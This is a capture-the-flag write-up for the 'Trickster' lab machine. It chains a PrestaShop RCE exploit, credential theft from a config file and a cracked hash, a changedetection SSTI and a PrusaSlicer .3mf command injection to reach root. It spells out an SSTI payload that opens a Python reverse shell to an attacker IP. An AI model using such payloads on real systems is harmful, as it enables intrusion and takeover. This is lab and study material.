Open TCP ports: 22, 80
![](images/Pasted%20image%2020240922165616.png)
![](images/Pasted%20image%2020240922165847.png)

* web site http://trickster.htb found at port 80
* subdomain found at http://shop.trickster.htb (shopping web page)
* the shop works with "prestashop"
* the shop runs MySQL in the back
* git repo exposed at http://shop.trickster.htb/.git/
* Found an interesting path, admin panel? (refs/heads/admin_panel)
* Found an admin panel at http://shop.trickster.htb/admin634ewutrx1jgitlooaj
* The admin panel is running on PrestaShop 8.1.5
* PrestaShop 8.1.5 is vulnerable to XSS and there's an exploit available for gaining RCE

https://github.com/aelmokhtar/CVE-2024-34716.git

After cloning the repo, I had to modify it a little bit so I could get the exploit working properly:

1. First I had to modify the reverse shell file inside the malicious.zip by setting my ip and the port 12345 (the one used by the exploit)

![](images/Pasted%20image%2020241006015217.png)

2. Second I ran the exploit providing the custom admin extension found via the .git exposed and the admin email address as follows:

![](images/Pasted%20image%2020241006015509.png)

After getting the shell as user "www-data" as usual in apache webpages, I found an interesting .php file in the directory "/var/www/prestashop/app/config" named  **parameters.php** and I found some DB credentials in there for MySQL:

![](images/Pasted%20image%2020241006021254.png)
`ps_user : prest@shop_o`

Once in the MySQL DB I found the user james's password hash, which I broke with john the ripper (the password hash was in the **ps_employee** table btw)

![](images/Pasted%20image%2020241006022458.png)

`james : alwaysandforever`

So the next thing to do is connecting to the user using ssh and I got the user flag.

**==PRIVILEGE ESCALATION==**

Once inside I had to run ==*fscan*== to discover another docker ip address being up
![](images/Pasted%20image%2020241006175742.png)

Now I'm going to search for active ports on **172.17.0.2**

![](images/Pasted%20image%2020241006180010.png)
Now that I know port 5000 is open, it's time for port-forwarding with ssh

![](images/Pasted%20image%2020241006180823.png)

Now, I got a login panel on my localhost:5000 
The system of the admin panel is **CHANGEDETECTION v0.45.20** which is vulnerable to SSTI via **CVE-2024-32651**

I was stuck in the admin panel for a while but I tried to access with the james password used before (**alwaysandforever**) and it worked.

now I have to reproduce the steps for the SSTI for that I did the following:

1. First I opened the http server on my machine and added it to change detection
![](images/Pasted%20image%2020241006184017.png)
2. Then I went to the edit tab and I made sure the URL, Time and Send notification are set

![](images/Pasted%20image%2020241006184140.png)
3. Then I switched to notifications tab and wrote the SSTI rebound shell script in the body

![](images/Pasted%20image%2020241006185234.png)

SSTI PAYLOAD:

`{{self.__init__.__globals__.__builtins__.__import__('os').system('python -c \'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("10.10.16.13",4444));os.dup2(s.fileno(),0); os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);import pty; pty.spawn("sh")\'') }}`

***The principle of the SSTI is that when the web app has any change, a notification will pop up to the admin in changedetection. But when the payload above is set, the notification will trigger the reverse shell to the attacker machine. It maybe won't work at the first time, but in this case the attacker has to trigger the check manually and get the revshell by netcat.***

Once everything is set, I saved the changes and now is time for me to make any change into the local attacker directory.

And now, since I've created an index.html (which supposes a change), and didn't receive the reverse shell, It's my turn to trigger the payload manually by checking for any change:

![](images/Pasted%20image%2020241006190934.png)
And now I got the root shell. But there's no root flag anywhere!:

![](images/Pasted%20image%2020241006191033.png)

I discovered I'm in a docker container, so I have to escape from it in order to get the root flag.

There's a directory "/datastorage/Backups" and two compressed files with '.br' extension. I managed to download them from the docker container to the target host with 'james' user and from the target host to my attacker machine. Then I had to install brotli in my system in order to decompress the files and....surprise!

I found the password for user adam in the target host:

`adam : adam_admin992`

by running 'sudo -l' as user adam I found out that there's a file that adam may run as sudo with no password.

![](images/Pasted%20image%2020241017152758.png)

So lets find out what's this about...

It seems to be prusaslicer v2.6.1 which is vulnerable to CVE-2023-47268

The instructions to exploit the CVE are detailed in searchsploit but basically I have to create a malitious .3mf file containing the command payload which will be executed by the root user

Steps:

1. First I copied the original .3mf file to me local machine and I edited it without decompresing to avoid issues
2. The first change I made was in the Metadata/Slic3r_PE.config file. I looked for the parameter "**post_process**" and set the payload there as follows:
![](images/Pasted%20image%2020241017181224.png)

3. The second change I made was because at the execution of PrusaSlicer, I was being prompted an error of indexes. I didn't understand at all the nature of the error but ChatGTP told me to change another parameter and I did so:

![](images/Pasted%20image%2020241017181527.png)

4. After all these modifications I re-uploaded the malicious .3mf file to the target host under the name of **PWNED.3mf** on the /tmp directory and finally, I ran PrusaSlicer with the parameter **-s** pointing to the malicious file to make it work (not without setting a listener on port 4444 first)

![](images/Pasted%20image%2020241017181905.png)

And BUM! I got a root shell

![](images/Pasted%20image%2020241017181939.png)
![](images/Pasted%20image%2020241017182025.png)
<h1 style="background-color: green; text-align: center; color: white;">TAGS</h1>

- Sistema: Linux
- Dificultad: Medium
- CVE-2024-34716
- XSS
- Prestashop
- MySQL
- Fscan
- Changedetection
- CVE-2024-32651
- SSTI
- Docker
- Brotli (.br)
- Prusaslicer
- CVE-2023-47268
